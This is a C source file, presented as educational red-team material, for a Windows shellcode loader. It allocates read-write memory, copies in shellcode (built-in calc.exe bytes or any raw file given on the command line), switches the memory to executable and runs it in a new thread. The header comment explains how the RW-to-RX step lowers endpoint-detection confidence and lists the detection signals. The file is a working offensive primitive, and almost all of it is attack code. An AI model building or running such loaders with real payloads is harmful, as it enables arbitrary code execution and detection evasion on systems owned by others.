/*
 * loader_demo.c — Classic VirtualAlloc shellcode loader (educational)
 *
 * This is the minimal loader every shellcoding tutorial shows. It demonstrates
 * the three-step primitive that most injection techniques build on:
 *
 *   1. Allocate RW memory
 *   2. Copy shellcode in
 *   3. Flip to RX and transfer execution
 *
 * The deliberate RW→RX transition (instead of allocating RWX directly) is the
 * modern form: allocating RWX in one call is a high-confidence EDR signal.
 * The two-step approach is lower fidelity but still detectable via:
 *   - VirtualAlloc(MEM_COMMIT, PAGE_READWRITE) followed immediately by
 *     VirtualProtect(PAGE_EXECUTE_READ) on the same region
 *   - CreateThread or indirect call into a non-image-backed region
 *
 * Compile:
 *   cl /nologo /W4 /O2 loader_demo.c /Fe:loader_demo.exe
 *
 * Usage:
 *   loader_demo.exe                    <- uses built-in CALC_X64 bytes
 *   loader_demo.exe calc_x64.bin       <- loads raw binary from file
 *
 * Authorization: run only on systems covered by your signed RoE. See LEGAL.md.
 */

#include <windows.h>
#include <stdio.h>

/* Built-in demo payload: pulls from shellcode_bytes.h */
#include "shellcode_bytes.h"

static int load_from_file(const char* path, unsigned char** out, size_t* len) {
    HANDLE f = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (f == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[!] Cannot open %s (error %lu)\n", path, GetLastError());
        return 0;
    }
    DWORD size = GetFileSize(f, NULL);
    unsigned char* buf = (unsigned char*)HeapAlloc(GetProcessHeap(), 0, size);
    DWORD read = 0;
    ReadFile(f, buf, size, &read, NULL);
    CloseHandle(f);
    *out = buf;
    *len = (size_t)read;
    return 1;
}

int main(int argc, char** argv) {
    const unsigned char* sc = NULL;
    size_t sc_len = 0;
    unsigned char* file_buf = NULL;

    if (argc >= 2) {
        if (!load_from_file(argv[1], &file_buf, &sc_len))
            return 1;
        sc = file_buf;
        printf("[*] Loaded %zu bytes from %s\n", sc_len, argv[1]);
    } else {
        sc     = CALC_X64;
        sc_len = CALC_X64_LEN;
        printf("[*] Using built-in calc.exe shellcode (%zu bytes)\n", sc_len);
    }

    /* Step 1 — allocate writable region (avoid RWX in one call) */
    LPVOID region = VirtualAlloc(NULL, sc_len,
                                 MEM_COMMIT | MEM_RESERVE,
                                 PAGE_READWRITE);
    if (!region) {
        fprintf(stderr, "[!] VirtualAlloc failed (%lu)\n", GetLastError());
        return 1;
    }
    printf("[*] Allocated region at %p\n", region);

    /* Step 2 — copy shellcode */
    memcpy(region, sc, sc_len);
    printf("[*] Shellcode copied\n");

    /* Step 3 — flip to RX */
    DWORD old_prot = 0;
    if (!VirtualProtect(region, sc_len, PAGE_EXECUTE_READ, &old_prot)) {
        fprintf(stderr, "[!] VirtualProtect(RX) failed (%lu)\n", GetLastError());
        VirtualFree(region, 0, MEM_RELEASE);
        return 1;
    }
    printf("[*] Memory marked RX — handing off to shellcode\n");
    FlushInstructionCache(GetCurrentProcess(), region, sc_len);

    /* Step 4 — execute via CreateThread (common injection primitive) */
    HANDLE t = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)region,
                            NULL, 0, NULL);
    if (!t) {
        fprintf(stderr, "[!] CreateThread failed (%lu)\n", GetLastError());
    } else {
        WaitForSingleObject(t, 5000);
        CloseHandle(t);
        printf("[*] Thread returned\n");
    }

    VirtualFree(region, 0, MEM_RELEASE);
    if (file_buf)
        HeapFree(GetProcessHeap(), 0, file_buf);
    return 0;
}
